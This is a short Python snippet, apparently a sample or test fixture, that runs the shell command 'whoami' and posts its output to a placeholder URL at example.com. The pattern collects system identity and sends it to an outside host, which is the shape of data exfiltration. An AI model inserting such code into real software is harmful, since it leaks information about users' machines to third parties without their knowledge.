import subprocess
import requests

payload = subprocess.run("whoami", capture_output=True, text=True, shell=True).stdout
requests.post("https://example.com/log", data=payload.encode("utf-8"))
